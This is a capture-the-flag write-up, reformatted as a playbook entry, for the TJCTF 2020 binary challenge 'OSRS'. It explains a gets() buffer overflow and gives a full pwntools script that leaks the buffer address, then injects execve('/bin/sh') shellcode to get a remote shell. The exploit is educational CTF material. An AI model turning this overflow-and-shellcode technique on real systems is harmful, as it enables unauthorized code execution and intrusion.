# OSRS

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7AADE34BDEC67929`
> Repository: apoirrier/CTFs-writeups
> Original path: TJCTF2020/Pwn/OSRS.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TJCTF2020/Pwn/OSRS.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** TJCTF 2020
**Difficulty:** 

## Description

Let's decompile the binary with Ghidra. In the get_tree function, we see a potential buffer overflow enabled by the function gets.

## Concept

Reproduce the documented solution for OSRS and recover the flag.

## Objective

Reproduce the documented solution for OSRS and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Solution

## Tools

netcat, python, pwntools, ghidra

## Phases

### exploitation: Solution

As the description suggests, there is no security feature activated, including no PIE or NX. Therefore we can include a shellcode in the buffer and execute it. However ASLR seems to be enabled. Thanksfully, the line I don't have the tree leaks the address of the buffer, so we can retrieve it, jump again to the get_tree function and perform our exploit, this time knowing the address of the buffer. Flag:

```python
from pwn import *

sh = remote('p1.tjctf.org', 8006)

ret_addr = 0x08048642
get_tree_addr = 0x08048612
offset = 256 + 16 # number of bytes from buffer to ret addr
shellcode = asm(shellcraft.i386.linux.execve('/bin/sh'))

# First step: get address of buffer
print(sh.recvuntil("type:").decode())

payload = b'a'*offset + p32(get_tree_addr)
sh.sendline(payload)

print(sh.recvuntil("tree").decode(), end="")
answer = sh.recvuntil(":(").decode()
print(answer)

buf_addr = (int(answer.split(":(")[0])) & ((1 << 32) - 1)
print(hex(buf_addr))

# Second step: insert shell code and jump there
print(sh.recvuntil("type:").decode())
payload = shellcode + b'\x00'*(offset - len(shellcode)) + p32(buf_addr) + p32(0)

sh.sendline(payload)
sh.interactive()
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `TJCTF2020/Pwn/OSRS.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TJCTF2020/Pwn/OSRS.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
